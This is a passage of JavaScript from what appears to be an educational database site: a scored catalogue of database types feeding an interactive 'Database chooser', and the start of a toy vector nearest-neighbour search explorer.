        c: { strict: 9, normal: 10, relaxed: 7 }, z: { small: 10, large: 5, global: 2 },
        why: 'The default system of record: transactions, constraints, joins, JSONB and a huge extension ecosystem (pgvector, PostGIS, TimescaleDB, Citus).',
        also: 'MySQL, SQL Server, Citus for very large tenants', watch: 'One primary takes every write: plan replicas, pooling and partitioning before one machine runs out.' },
      { id: 'mysql', fam: 'Relational', m: '02-relational-databases', sor: 1,
        p: { any: 'MySQL or MariaDB', aws: 'Amazon RDS or Aurora MySQL', gcp: 'Cloud SQL for MySQL', azure: 'Azure Database for MySQL', oss: 'MySQL 8.4 LTS or MariaDB', edge: 'PlanetScale (Vitess) over HTTP', baas: 'PlanetScale' },
        a: { edge: 4, baas: 2 },
        s: { rel: 9, doc: 4, kv: 5, wide: 3, graph: 2, ts: 4, text: 3, vec: 4 }, l: { oltp: 10, read: 8, write: 6, olap: 2, search: 3, realtime: 3 },
        c: { strict: 8, normal: 10, relaxed: 7 }, z: { small: 10, large: 6, global: 2 },
        why: 'Simple, very high-volume transactions with a vast ecosystem of tools and hosting; scales out with Vitess.',
        also: 'PostgreSQL, TiDB for a MySQL-compatible distributed option', watch: 'Fewer advanced types and extensions than PostgreSQL; check which fork, version line and licence you run.' },
      { id: 'dsql', fam: 'Distributed SQL', m: '03-distributed-sql', sor: 1,
        p: { any: 'CockroachDB, YugabyteDB or TiDB', aws: 'Amazon Aurora DSQL', gcp: 'Google Spanner', azure: 'CockroachDB or YugabyteDB on Azure', oss: 'YugabyteDB (Apache 2.0) or TiDB' },
        s: { rel: 10, doc: 5, kv: 6, wide: 4, graph: 3, ts: 4, text: 3, vec: 4 }, l: { oltp: 9, read: 7, write: 7, olap: 3, search: 2, realtime: 3 },
        c: { strict: 10, normal: 9, relaxed: 5 }, z: { small: 3, large: 10, global: 10 },
        why: 'SQL and ACID transactions spread over many nodes and regions, with automatic sharding and Raft replication that survives a zone or region failing.',
        also: 'Vitess or Citus to shard an existing MySQL or PostgreSQL', watch: 'Cross-region writes cost tens to hundreds of milliseconds, clients must retry conflicts, and you run at least three nodes.' },
      { id: 'sqlite', fam: 'Embedded relational', m: '02-relational-databases', sor: 1,
        p: { any: 'SQLite', embedded: 'SQLite', edge: 'Cloudflare D1 or Turso (SQLite)', oss: 'SQLite with Litestream backups' },
        a: { embedded: 10, edge: 6, oss: 3 },
        s: { rel: 9, doc: 5, kv: 6, wide: 2, graph: 2, ts: 3, text: 4, vec: 3 }, l: { oltp: 7, read: 8, write: 3, olap: 3, search: 3, realtime: 2 },
        c: { strict: 7, normal: 8, relaxed: 7 }, z: { small: 9, large: 1, global: 2 },
        why: 'A whole SQL database in one file inside your process: no server, no network hop, nothing to operate.',
        also: 'DuckDB for analytics, libSQL for replication', watch: 'One writer at a time and no built-in replication: add Litestream, Turso or D1 when you need copies.' },
      { id: 'redis', fam: 'In-memory key-value', m: '04-key-value-in-memory', sor: 0,
        p: { any: 'Redis or Valkey', aws: 'Amazon ElastiCache or MemoryDB (Valkey)', gcp: 'Memorystore for Valkey', azure: 'Azure Managed Redis', oss: 'Valkey (BSD) or Redis 8 (AGPLv3)', edge: 'Upstash Redis over HTTP', baas: 'Upstash Redis' },
        a: { edge: 6, baas: 2 },
        s: { rel: 1, doc: 4, kv: 10, wide: 3, graph: 1, ts: 4, text: 3, vec: 5 }, l: { oltp: 5, read: 10, write: 7, olap: 1, search: 3, realtime: 7 },
        c: { strict: 3, normal: 6, relaxed: 10 }, z: { small: 9, large: 9, global: 4 },
        why: 'Sub-millisecond reads and rich data structures: caches, sessions, rate limits, leaderboards (sorted sets), queues and pub/sub.',
        also: 'Dragonfly, Memcached for a plain cache', watch: 'Memory is the limit and persistence is optional: keep the source of truth somewhere durable.' },
      { id: 'dynamo', fam: 'Managed key-value and document', m: '04-key-value-in-memory', sor: 1,
        p: { any: 'DynamoDB or Cosmos DB', aws: 'Amazon DynamoDB', gcp: 'Firestore or Bigtable', azure: 'Azure Cosmos DB for NoSQL', edge: 'DynamoDB global tables' },
        a: { aws: 6, edge: 3 },
        s: { rel: 3, doc: 7, kv: 10, wide: 7, graph: 1, ts: 4, text: 1, vec: 3 }, l: { oltp: 7, read: 9, write: 9, olap: 1, search: 1, realtime: 4 },
        c: { strict: 5, normal: 8, relaxed: 9 }, z: { small: 6, large: 10, global: 8 },
        why: 'Serverless key-value and document storage with single-digit millisecond reads at any scale and pay-per-request pricing.',
        also: 'ScyllaDB or Cassandra to self-host the same shape', watch: 'Design keys around known access patterns up front; ad-hoc queries and analytics need another store.' },
      { id: 'mongo', fam: 'Document', m: '05-document-wide-column', sor: 1,
        p: { any: 'MongoDB Atlas', aws: 'MongoDB Atlas or Amazon DocumentDB', gcp: 'MongoDB Atlas or Firestore', azure: 'Azure Cosmos DB for MongoDB', oss: 'MongoDB Community or FerretDB', baas: 'MongoDB Atlas with Search and Vector Search' },
        s: { rel: 5, doc: 10, kv: 7, wide: 4, graph: 2, ts: 5, text: 5, vec: 6 }, l: { oltp: 8, read: 8, write: 7, olap: 3, search: 6, realtime: 6 },
        c: { strict: 6, normal: 9, relaxed: 9 }, z: { small: 8, large: 8, global: 6 },
        why: 'Flexible JSON documents that match your objects, rich queries and indexes, change streams and built-in sharding.',
        also: 'PostgreSQL JSONB, Couchbase', watch: 'Model around access patterns; many-to-many relationships and rules that span documents are harder than in SQL.' },
      { id: 'firestore', fam: 'Realtime document platform', m: '08-serverless-edge-baas', sor: 1,
        p: { any: 'Firebase (Cloud Firestore)', gcp: 'Cloud Firestore', baas: 'Firebase (Cloud Firestore)' },
        a: { baas: 8, gcp: 6, edge: 2 },
        s: { rel: 3, doc: 9, kv: 6, wide: 2, graph: 1, ts: 2, text: 1, vec: 3 }, l: { oltp: 6, read: 7, write: 5, olap: 1, search: 1, realtime: 10 },
        c: { strict: 4, normal: 7, relaxed: 8 }, z: { small: 9, large: 6, global: 5 },
        why: 'Realtime listeners and offline caching in the client SDKs, with authentication and security rules included.',
        also: 'Supabase, Convex, Appwrite', watch: 'Per-read pricing, limited query shapes and lock-in to Google; plan exports and analytics early.' },
      { id: 'supabase', fam: 'Postgres backend-as-a-service', m: '08-serverless-edge-baas', sor: 1,
        p: { any: 'Supabase', baas: 'Supabase', oss: 'Supabase self-hosted, or PocketBase', edge: 'Supabase with Edge Functions' },
        a: { baas: 10, edge: 4, oss: 2 },
        s: { rel: 10, doc: 7, kv: 4, wide: 2, graph: 3, ts: 4, text: 5, vec: 7 }, l: { oltp: 9, read: 7, write: 5, olap: 3, search: 5, realtime: 8 },
        c: { strict: 8, normal: 10, relaxed: 7 }, z: { small: 10, large: 5, global: 2 },
        why: 'Plain PostgreSQL plus authentication, an instant REST and GraphQL API, row level security, realtime, file storage and pgvector.',
        also: 'Firebase, Appwrite, Nhost, PocketBase', watch: 'Authorization lives in row level security policies: test them, and never ship the service key to a browser.' },
      { id: 'neon', fam: 'Serverless PostgreSQL', m: '08-serverless-edge-baas', sor: 1,
        p: { any: 'Neon', aws: 'Aurora Serverless v2 or Neon', edge: 'Neon or Prisma Postgres', baas: 'Neon' },
        a: { edge: 8, baas: 4 },
        s: { rel: 10, doc: 7, kv: 4, wide: 2, graph: 3, ts: 4, text: 4, vec: 7 }, l: { oltp: 9, read: 7, write: 5, olap: 3, search: 4, realtime: 3 },
        c: { strict: 8, normal: 10, relaxed: 7 }, z: { small: 10, large: 4, global: 2 },
        why: 'PostgreSQL that scales to zero and branches like Git: a database per pull request, per tenant or per AI agent.',
        also: 'Supabase, PlanetScale Postgres, Aurora Serverless v2', watch: 'Cold starts after idling and connection limits from serverless functions: use the pooler or the HTTP driver.' },
      { id: 'turso', fam: 'Edge SQLite', m: '08-serverless-edge-baas', sor: 1,
        p: { any: 'Turso or Cloudflare D1', edge: 'Turso or Cloudflare D1', embedded: 'libSQL with embedded replicas', oss: 'libSQL (sqld)' },
        a: { edge: 10, embedded: 6, baas: 3 },
        s: { rel: 8, doc: 4, kv: 6, wide: 2, graph: 2, ts: 3, text: 3, vec: 4 }, l: { oltp: 6, read: 9, write: 3, olap: 2, search: 3, realtime: 3 },
        c: { strict: 5, normal: 7, relaxed: 8 }, z: { small: 9, large: 4, global: 7 },
        why: 'SQLite close to users: read replicas at the edge or inside the app, and cheap database-per-tenant designs.',
        also: 'Durable Objects with SQLite storage, Neon', watch: 'Writes still go to one primary per database, and each database has size limits. Supabase announced in October 2026 that it is acquiring Turso, so check the roadmap.' },
      { id: 'sync', fam: 'Local-first sync', m: '08-serverless-edge-baas', sor: 0,
        p: { any: 'SQLite on the device with PowerSync or Electric', baas: 'Supabase or Firebase with a sync engine', embedded: 'SQLite with PowerSync or Electric', oss: 'Electric with PostgreSQL' },
        a: { embedded: 8, baas: 4, edge: 4 },
        s: { rel: 7, doc: 7, kv: 5, wide: 2, graph: 1, ts: 2, text: 2, vec: 2 }, l: { oltp: 5, read: 7, write: 4, olap: 1, search: 2, realtime: 10 },
        c: { strict: 2, normal: 7, relaxed: 8 }, z: { small: 9, large: 5, global: 6 },
        why: 'The app reads and writes a local copy, so it works offline and feels instant, and a sync engine reconciles with the server.',
        also: 'Firestore offline mode, Couchbase Lite, Zero', watch: 'You must decide how conflicting edits merge, and sync rules decide what each device may see.' },
      { id: 'cassandra', fam: 'Wide-column', m: '05-document-wide-column', sor: 1,
        p: { any: 'Apache Cassandra or ScyllaDB', aws: 'Amazon Keyspaces', gcp: 'Cloud Bigtable', azure: 'Azure Cosmos DB for Apache Cassandra', oss: 'Apache Cassandra 5' },
        s: { rel: 2, doc: 4, kv: 8, wide: 10, graph: 3, ts: 8, text: 2, vec: 4 }, l: { oltp: 5, read: 7, write: 10, olap: 2, search: 2, realtime: 3 },
        c: { strict: 2, normal: 5, relaxed: 10 }, z: { small: 2, large: 10, global: 9 },
        why: 'Massive write throughput, linear scale-out and multi-datacenter replication with no single primary.',
        also: 'DynamoDB, Bigtable', watch: 'One table per query, no joins and eventual consistency by default; overkill below a few terabytes.' },
      { id: 'graph', fam: 'Graph', m: '06-graph-time-series-search', sor: 0,
        p: { any: 'Neo4j or Memgraph', aws: 'Amazon Neptune', gcp: 'Spanner Graph or Neo4j AuraDB', azure: 'Neo4j AuraDB on Azure', oss: 'Neo4j Community or Memgraph', baas: 'Neo4j AuraDB' },
        s: { rel: 5, doc: 3, kv: 2, wide: 2, graph: 10, ts: 2, text: 3, vec: 5 }, l: { oltp: 6, read: 8, write: 4, olap: 5, search: 4, realtime: 3 },
        c: { strict: 6, normal: 8, relaxed: 8 }, z: { small: 9, large: 5, global: 3 },
        why: 'Traversals over many hops (friends of friends, fraud rings, recommendations, GraphRAG) stay fast as the data grows.',
        also: 'Apache AGE or recursive SQL in PostgreSQL for light graph needs', watch: 'Graphs are hard to shard and supernodes hurt; keep the system of record elsewhere if most queries are not traversals.' },
      { id: 'tsdb', fam: 'Time-series', m: '06-graph-time-series-search', sor: 0,
        p: { any: 'TimescaleDB, InfluxDB 3 or QuestDB', aws: 'Amazon Timestream for InfluxDB', gcp: 'TimescaleDB or Bigtable', azure: 'Azure Data Explorer or TimescaleDB', oss: 'TimescaleDB, InfluxDB 3 Core or QuestDB' },
        s: { rel: 5, doc: 3, kv: 3, wide: 6, graph: 1, ts: 10, text: 2, vec: 2 }, l: { oltp: 3, read: 6, write: 10, olap: 8, search: 2, realtime: 4 },
        c: { strict: 3, normal: 6, relaxed: 10 }, z: { small: 8, large: 8, global: 4 },
        why: 'Fast ingest of timestamped data, heavy compression, downsampling, retention policies and time-bucketed queries.',
        also: 'Prometheus for infrastructure metrics, ClickHouse', watch: 'High-cardinality tags and out-of-order writes; decide retention before the data piles up.' },
      { id: 'search', fam: 'Search engine', m: '06-graph-time-series-search', sor: 0,
        p: { any: 'Elasticsearch or OpenSearch', aws: 'Amazon OpenSearch Service', gcp: 'Elastic Cloud on Google Cloud', azure: 'Foundry IQ (formerly Azure AI Search) or Elastic Cloud', oss: 'OpenSearch (Apache 2.0)' },
        s: { rel: 2, doc: 7, kv: 2, wide: 4, graph: 1, ts: 5, text: 10, vec: 7 }, l: { oltp: 2, read: 7, write: 6, olap: 6, search: 10, realtime: 3 },
        c: { strict: 1, normal: 4, relaxed: 10 }, z: { small: 5, large: 9, global: 5 },
        why: 'Full-text relevance, facets, aggregations, log analytics and hybrid keyword plus vector search at scale.',
        also: 'Solr, Vespa, ParadeDB inside PostgreSQL', watch: 'Not a system of record: feed it from your database with change data capture and budget for running the cluster.' },
      { id: 'meili', fam: 'Instant search', m: '06-graph-time-series-search', sor: 0,
        p: { any: 'Meilisearch, Typesense or Algolia', oss: 'Meilisearch or Typesense', baas: 'Algolia or Meilisearch Cloud' },
        a: { baas: 3, oss: 3 },
        s: { rel: 2, doc: 6, kv: 2, wide: 1, graph: 1, ts: 1, text: 10, vec: 5 }, l: { oltp: 1, read: 8, write: 3, olap: 1, search: 10, realtime: 3 },
        c: { strict: 1, normal: 5, relaxed: 10 }, z: { small: 10, large: 5, global: 4 },
        why: 'Search-as-you-type with typo tolerance, facets and good relevance out of the box, simple to run.',
        also: 'PostgreSQL full-text search for small catalogs', watch: 'Built for site and product search, not logs or analytics; keep the index fed from your database.' },
      { id: 'clickhouse', fam: 'Real-time analytics', m: '07-analytics-olap', sor: 0,
        p: { any: 'ClickHouse', aws: 'ClickHouse Cloud or Amazon Redshift', gcp: 'ClickHouse Cloud or BigQuery', azure: 'ClickHouse Cloud or Azure Data Explorer', oss: 'ClickHouse', baas: 'Tinybird (ClickHouse with API endpoints)', edge: 'Tinybird API endpoints' },
        a: { baas: 2, edge: 1 },
        s: { rel: 7, doc: 4, kv: 2, wide: 6, graph: 1, ts: 9, text: 4, vec: 4 }, l: { oltp: 1, read: 5, write: 8, olap: 10, search: 4, realtime: 4 },
        c: { strict: 1, normal: 4, relaxed: 10 }, z: { small: 6, large: 10, global: 5 },
        why: 'A column store that aggregates billions of rows in well under a second: user-facing dashboards, product analytics, logs and traces.',
        also: 'Apache Pinot, Druid, StarRocks', watch: 'Not for transactions or frequent single-row updates; load it with change data capture or a stream.' },
      { id: 'warehouse', fam: 'Data warehouse or lakehouse', m: '07-analytics-olap', sor: 0,
        p: { any: 'Snowflake, BigQuery or Databricks SQL', aws: 'Amazon Redshift or Snowflake', gcp: 'BigQuery', azure: 'Microsoft Fabric or Azure Databricks', oss: 'Apache Iceberg tables with Trino or Spark' },
        a: { gcp: 5, oss: 1 },
        s: { rel: 9, doc: 4, kv: 1, wide: 5, graph: 1, ts: 6, text: 3, vec: 4 }, l: { oltp: 1, read: 3, write: 4, olap: 10, search: 3, realtime: 1 },
        c: { strict: 1, normal: 4, relaxed: 9 }, z: { small: 4, large: 10, global: 6 },
        why: 'Company-wide analytics and BI over all your data, with storage and compute separated and SQL for everyone.',
        also: 'ClickHouse for low-latency dashboards, DuckDB for small data', watch: 'Queries take seconds and cost follows usage: not for user-facing request paths.' },
      { id: 'duckdb', fam: 'Embedded analytics', m: '07-analytics-olap', sor: 0,
        p: { any: 'DuckDB or MotherDuck', embedded: 'DuckDB', oss: 'DuckDB' },
        a: { embedded: 10, oss: 3 },
        s: { rel: 9, doc: 4, kv: 1, wide: 3, graph: 1, ts: 6, text: 2, vec: 3 }, l: { oltp: 1, read: 4, write: 3, olap: 10, search: 2, realtime: 1 },
        c: { strict: 2, normal: 5, relaxed: 9 }, z: { small: 10, large: 4, global: 1 },
        why: 'Columnar SQL inside your process: query Parquet, CSV and Iceberg files on a laptop, in a notebook or in CI.',
        also: 'chDB, Polars, MotherDuck for sharing', watch: 'One process writes at a time; for many concurrent users use MotherDuck or a warehouse.' },
      { id: 'pgvector', fam: 'Vectors next to your data', m: '09-vector-ai-databases', sor: 1,
        p: { any: 'PostgreSQL with pgvector', aws: 'Aurora or RDS PostgreSQL with pgvector', gcp: 'AlloyDB AI or Cloud SQL with pgvector', azure: 'Azure Database for PostgreSQL with pgvector', oss: 'PostgreSQL with pgvector', baas: 'Supabase with pgvector', edge: 'Neon with pgvector', embedded: 'SQLite with sqlite-vec' },
        a: { baas: 6, edge: 4, embedded: 4 },
        s: { rel: 9, doc: 6, kv: 3, wide: 2, graph: 3, ts: 3, text: 6, vec: 10 }, l: { oltp: 7, read: 7, write: 5, olap: 3, search: 9, realtime: 3 },
        c: { strict: 7, normal: 9, relaxed: 8 }, z: { small: 10, large: 5, global: 2 },
        why: 'Embeddings in the same database as the rows they describe: one query can filter, join and rank by similarity, inside a transaction.',
        also: 'The vector search built into MongoDB Atlas, Redis, OpenSearch or your cloud database', watch: 'Past tens of millions of vectors or very high query rates, HNSW indexes need lots of memory: tune or move to a dedicated engine.' },
      { id: 'vecdb', fam: 'Dedicated vector database', m: '09-vector-ai-databases', sor: 0,
        p: { any: 'Qdrant, Pinecone, Weaviate or Milvus', aws: 'Pinecone, OpenSearch Serverless or S3 Vectors', gcp: 'Vertex AI Vector Search or Pinecone', azure: 'Foundry IQ (formerly Azure AI Search) or Cosmos DB vector search', oss: 'Qdrant, Weaviate or Milvus', baas: 'Pinecone (serverless)', edge: 'Upstash Vector or Turbopuffer', embedded: 'LanceDB or Chroma' },
        a: { baas: 3, edge: 3, embedded: 6 },
        s: { rel: 1, doc: 5, kv: 3, wide: 2, graph: 1, ts: 1, text: 5, vec: 10 }, l: { oltp: 2, read: 8, write: 5, olap: 2, search: 10, realtime: 3 },
        c: { strict: 1, normal: 6, relaxed: 10 }, z: { small: 6, large: 10, global: 6 },
        why: 'Built for very many embeddings: fast filtered approximate search, quantisation, multi-tenancy and hybrid search.',
        also: 'Chroma or LanceDB for prototypes, Turbopuffer for huge cold collections', watch: 'A second system to keep in sync with your source data; measure recall on your own queries.' },
      { id: 'ledger', fam: 'Ledger database', m: '10-choosing-a-database', sor: 1,
        p: { any: 'TigerBeetle, next to PostgreSQL', oss: 'TigerBeetle' },
        a: { oss: 3 },
        s: { rel: 7, doc: 1, kv: 4, wide: 1, graph: 1, ts: 2, text: 1, vec: 1 }, l: { oltp: 10, read: 5, write: 9, olap: 1, search: 1, realtime: 2 },
        c: { strict: 10, normal: 5, relaxed: 0 }, z: { small: 6, large: 9, global: 4 },
        why: 'Double-entry accounts and transfers with strict serializability at very high transaction rates.',
        also: 'PostgreSQL double-entry tables for most companies', watch: 'It does one job: users, products and metadata live in a general-purpose database beside it.' }
    ];
    var PAIR = {
      oltp: 'Redis or Valkey for caching, sessions, rate limits and idempotency keys',
      read: 'a cache (Redis or Valkey) and read replicas',
      write: 'a log or stream (Kafka, Redpanda) in front and object storage for cold data',
      olap: 'change data capture from your transactional database into the analytics store',
      search: 'change data capture from the system of record to keep the index fresh',
      realtime: 'a pub/sub channel or sync engine that pushes changes to clients'
    };
    function sel(k) {
      return '<label class="play-mini">' + esc(Q[k][0]) + ' <select class="play-select" data-f="' + k + '">' +
        Q[k][1].map(function (o) { return '<option value="' + o[0] + '">' + esc(o[1]) + '</option>'; }).join('') + '</select></label>';
    }
    frame(box, 'Database chooser', '' +
      '<p class="play-label">Start from a scenario</p>' +
      '<div class="db-presets">' + Object.keys(PRESETS).map(function (k) { return '<button type="button" class="play-btn ghost sm" data-p="' + k + '" aria-pressed="false">' + esc(PRESETS[k][0]) + '</button>'; }).join('') + '</div>' +
      '<p class="play-hint" data-o="note"></p>' +
      '<p class="play-label">Or describe it</p>' +
      '<div class="db-pick-grid">' + ['shape', 'load', 'cons', 'scale', 'host'].map(sel).join('') + '</div>' +
      '<ol class="db-results" data-o="list"></ol>' +
      '<p class="play-result" data-o="pair"></p>' +
      '<p class="play-msg">The score weighs the shape of your data most, then the workload, scale, correctness and where it runs. Real decisions also depend on what your team already knows and runs, cost, licences and compliance, so treat the top results as a shortlist and test two or three with your own data and queries.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); };
    var root = dbRoot();
    function run() {
      var v = { shape: f('shape').value, load: f('load').value, cons: f('cons').value, scale: f('scale').value, host: f('host').value };
      var max = v.host === 'any' ? 90 : 100;
      var ranked = C.map(function (c) {
        var bonus = 0;
        if (v.host !== 'any') bonus = c.a && c.a[v.host] != null ? c.a[v.host] : (c.p[v.host] ? 3 : (v.host === 'embedded' ? -8 : -5));
        var raw = 3 * (c.s[v.shape] || 1) + 2.5 * (c.l[v.load] || 1) + 1.5 * (c.c[v.cons] != null ? c.c[v.cons] : 1) + 2 * (c.z[v.scale] || 1) + bonus;
        return { c: c, fit: Math.max(0, Math.min(99, Math.round(raw / max * 100))) };
      }).sort(function (a, b) { return b.fit - a.fit; });
      var seen = {}, top = [];
      ranked.forEach(function (r) {
        var name = r.c.p[v.host] || r.c.p.any;
        if (top.length < 4 && !seen[name]) { seen[name] = 1; top.push(r); }
      });
      $('[data-o=list]', box).innerHTML = top.map(function (r, i) {
        var c = r.c, name = c.p[v.host] || c.p.any;
        return '<li class="db-result' + (i === 0 ? ' is-top' : '') + '"><span class="db-rank">' + (i + 1) + '</span>' +
          '<p class="db-name">' + esc(name) + '<small>' + esc(c.fam) + '</small><span class="db-fit">' + r.fit + '% fit</span></p>' +
          '<p class="db-why">' + esc(c.why) + ' Also consider: ' + esc(c.also) + '.</p>' +
          '<p class="db-also"><strong>Watch out:</strong> ' + esc(c.watch) + ' <a href="' + root + '/databases/' + c.m + '.html">Read module ' + c.m.slice(0, 2) + '</a></p></li>';
      }).join('');
      var best = top[0].c, pair = $('[data-o=pair]', box);
      pair.className = 'play-result ok';
      pair.innerHTML = best.sor ?
        '<strong>' + esc(best.p[v.host] || best.p.any) + '</strong> can be your system of record. Add specialists only when you measure a need; for this workload the usual first addition is ' + esc(PAIR[v.load]) + '.' :
        '<strong>' + esc(best.p[v.host] || best.p.any) + '</strong> is a specialist store. Keep a system of record beside it (usually PostgreSQL or MySQL) and feed it from there with change data capture or a stream, so the copies cannot drift.';
    }
    function preset(k) {
      var p = PRESETS[k]; if (!p) return;
      var vals = p[1].split(' ');
      ['shape', 'load', 'cons', 'scale', 'host'].forEach(function (n, i) { f(n).value = vals[i]; });
      $('[data-o=note]', box).textContent = p[2];
      $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', b.getAttribute('data-p') === k ? 'true' : 'false'); });
      run();
    }
    $all('[data-f]', box).forEach(function (el) {
      el.addEventListener('change', function () {
        $('[data-o=note]', box).textContent = '';
        $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', 'false'); });
        run();
      });
    });
    $all('[data-p]', box).forEach(function (b) { b.addEventListener('click', function () { preset(b.getAttribute('data-p')); }); });
    if (PRESETS[opt(box, 'preset', 'api')]) preset(opt(box, 'preset', 'api')); else run();
  };

  /* vectors: nearest-neighbour search in a two-dimensional embedding space */
  PLAY.vectors = function (box) {
    var CATS = {
      outerwear: ['Outerwear', 'hsl(212,62%,46%)'], footwear: ['Footwear', 'hsl(28,74%,44%)'],
      camping: ['Camping', 'hsl(145,48%,34%)'], electronics: ['Electronics', 'hsl(278,46%,52%)'],
      kitchen: ['Kitchen', 'hsl(352,62%,48%)'], books: ['Books', 'hsl(190,60%,34%)']
    };
    var P = [
      ['Waterproof rain jacket', 'outerwear', -0.70, 0.40], ['Packable rain poncho', 'outerwear', -0.82, 0.30],
      ['Down parka', 'outerwear', -0.45, 0.62], ['Fleece pullover', 'outerwear', -0.40, 0.42],
      ['Windbreaker', 'outerwear', -0.62, 0.22], ['Ski jacket', 'outerwear', -0.30, 0.75],
      ['Softshell jacket', 'outerwear', -0.55, 0.52], ['Rain hat', 'outerwear', -0.88, 0.48],
      ['Thermal gloves', 'outerwear', -0.24, 0.60],
      ['Hiking boots', 'footwear', 0.02, 0.62], ['Rain boots', 'footwear', -0.30, 0.48],
      ['Trail running shoes', 'footwear', 0.12, 0.80], ['Wool hiking socks', 'footwear', -0.10, 0.70],
      ['Sandals', 'footwear', 0.06, 0.40], ['Snow boots', 'footwear', -0.16, 0.88],
      ['Two-person tent', 'camping', 0.55, 0.45], ['Sleeping bag', 'camping', 0.40, 0.60],
      ['Camping stove', 'camping', 0.64, 0.25], ['Headlamp', 'camping', 0.72, 0.42],
      ['Hiking backpack', 'camping', 0.28, 0.48], ['Water filter', 'camping', 0.50, 0.20],
      ['Trekking poles', 'camping', 0.22, 0.70],
      ['Laptop', 'electronics', 0.60, -0.40], ['Noise-cancelling headphones', 'electronics', 0.42, -0.56],
      ['Smartphone', 'electronics', 0.74, -0.30], ['GPS watch', 'electronics', 0.45, -0.05],
      ['Webcam', 'electronics', 0.68, -0.56], ['E-reader', 'electronics', 0.25, -0.62],
      ['Action camera', 'electronics', 0.58, 0.06], ['Power bank', 'electronics', 0.82, -0.12],
      ['Espresso machine', 'kitchen', -0.62, -0.45], ['Electric kettle', 'kitchen', -0.48, -0.30],
      ['Coffee grinder', 'kitchen', -0.72, -0.58], ['Blender', 'kitchen', -0.40, -0.64],
      ['Frying pan', 'kitchen', -0.30, -0.46], ['Travel mug', 'kitchen', -0.18, -0.20],
      ['Insulated bottle', 'kitchen', 0.06, 0.12],
      ['Trail guide book', 'books', 0.12, 0.28], ['Coffee cookbook', 'books', -0.36, -0.80],
      ['Thriller novel', 'books', 0.05, -0.84], ['Camp cooking book', 'books', 0.06, -0.16],
      ['Photography handbook', 'books', 0.36, -0.30]
    ].map(function (r) { return { name: r[0], cat: r[1], x: r[2], y: r[3] }; });
    var QS = [
      ['waterproof jacket for rain', -0.74, 0.34], ['warm gear for a winter hike', -0.26, 0.70],
      ['weekend camping trip', 0.45, 0.48], ['gift for a coffee lover', -0.62, -0.62],
      ['work-from-home setup', 0.60, -0.46], ['a vague query near the centre', -0.12, 0.08]
    ];
    var N = P.length, S = 340, MID = 170, SC = 150, UPPER = [4, 9, 16, 20, 22, 27, 31, 36], ENTRY = 27;
    var q = { x: QS[0][1], y: QS[0][2] }, qname = QS[0][0], graphs = {};
    function sx(x) { return (MID + x * SC).toFixed(1); }
    function sy(y) { return (MID - y * SC).toFixed(1); }
    function l2(a, b) { var dx = a.x - b.x, dy = a.y - b.y; return Math.sqrt(dx * dx + dy * dy); }
    function cosd(a, b) {
      var na = Math.sqrt(a.x * a.x + a.y * a.y), nb = Math.sqrt(b.x * b.x + b.y * b.y);
      if (na < 1e-9 || nb < 1e-9) return 1;
      return 1 - (a.x * b.x + a.y * b.y) / (na * nb);
    }
    function knn(idx, M, dist) {
      var g = {};
      idx.forEach(function (i) { g[i] = []; });
      idx.forEach(function (i) {
        idx.filter(function (j) { return j !== i; })
          .map(function (j) { return [j, dist(P[i], P[j])]; })
          .sort(function (a, b) { return a[1] - b[1]; }).slice(0, M)
          .forEach(function (o) { if (g[i].indexOf(o[0]) < 0) g[i].push(o[0]); if (g[o[0]].indexOf(i) < 0) g[o[0]].push(i); });
      });
      /* Nearest-neighbour links alone leave each cluster an island. Add a minimum
         spanning tree so every node is reachable, as HNSW keeps some long links. */
      var inTree = [idx[0]], rest = idx.slice(1);
      while (rest.length) {
        var bestD = Infinity, bi = -1, bj = -1;
        inTree.forEach(function (i) { rest.forEach(function (j) { var dd = dist(P[i], P[j]); if (dd < bestD) { bestD = dd; bi = i; bj = j; } }); });
        if (g[bi].indexOf(bj) < 0) { g[bi].push(bj); g[bj].push(bi); }
        inTree.push(bj); rest.splice(rest.indexOf(bj), 1);
      }
      return g;
    }
    function graph(metric) {
      if (!graphs[metric]) {
        var dist = metric === 'l2' ? l2 : cosd, all = [];
        for (var i = 0; i < N; i++) all.push(i);
        graphs[metric] = { g0: knn(all, 2, dist), g1: knn(UPPER, 2, dist) };
      }
      return graphs[metric];
    }
    var catOpts = '<option value="all">Any category</option>' + Object.keys(CATS).map(function (k) { return '<option value="' + k + '">' + CATS[k][0] + '</option>'; }).join('');
    var kOpts = [1, 2, 3, 4, 5, 6, 8].map(function (n) { return '<option value="' + n + '">' + n + '</option>'; }).join('');
    var efOpts = [1, 2, 3, 4, 6, 8, 12, 16].map(function (n) { return '<option value="' + n + '">' + n + '</option>'; }).join('');
    frame(box, 'Vector search explorer', '' +
      '<div class="play-row wrap">' +
        '<label class="play-mini">Similarity <select class="play-select" data-f="metric"><option value="cosine">Cosine</option><option value="l2">Euclidean (L2)</option></select></label>' +
        '<label class="play-mini">Results k <select class="play-select" data-f="k">' + kOpts + '</select></label>' +
        '<label class="play-mini">Search <select class="play-select" data-f="mode"><option value="exact">Exact (compare all)</option><option value="ann">Approximate (HNSW-style)</option></select></label>' +
        '<label class="play-mini">Beam width ef <select class="play-select" data-f="ef">' + efOpts + '</select></label>' +
      '</div>' +
      '<div class="play-row wrap">' +
        '<label class="play-mini">Filter <select class="play-select" data-f="cat">' + catOpts + '</select></label>' +
        '<label class="play-mini">Apply the filter <select class="play-select" data-f="fmode"><option value="pre">Before or during the search</option><option value="post">After the search</option></select></label>' +
      '</div>' +
      '<p class="play-label">Search for</p>' +
      '<div class="db-presets">' + QS.map(function (s, i) { return '<button type="button" class="play-btn ghost sm" data-q="' + i + '">' + esc(s[0]) + '</button>'; }).join('') + '</div>' +
      '<div class="db-vec-wrap">' +
        '<svg class="db-vec" viewBox="0 0 ' + S + ' ' + S + '" role="img" aria-label="Products as points in a two-dimensional embedding space, with the query point and its nearest neighbours" data-o="pic"></svg>' +
        '<div><p class="play-label">Query: <span data-o="qname"></span></p><ol class="db-hits" data-o="hits"></ol><p class="play-result" data-o="res"></p>' +
        '<div class="db-legend">' + Object.keys(CATS).map(function (k) { return '<span><i style="background:' + CATS[k][1] + '"></i>' + CATS[k][0] + '</span>'; }).join('') + '</div>' +
        '<p class="play-hint">Yellow ring: compared during the search. Dark ring: returned. Faded: removed by the filter.</p></div>' +
      '</div>' +
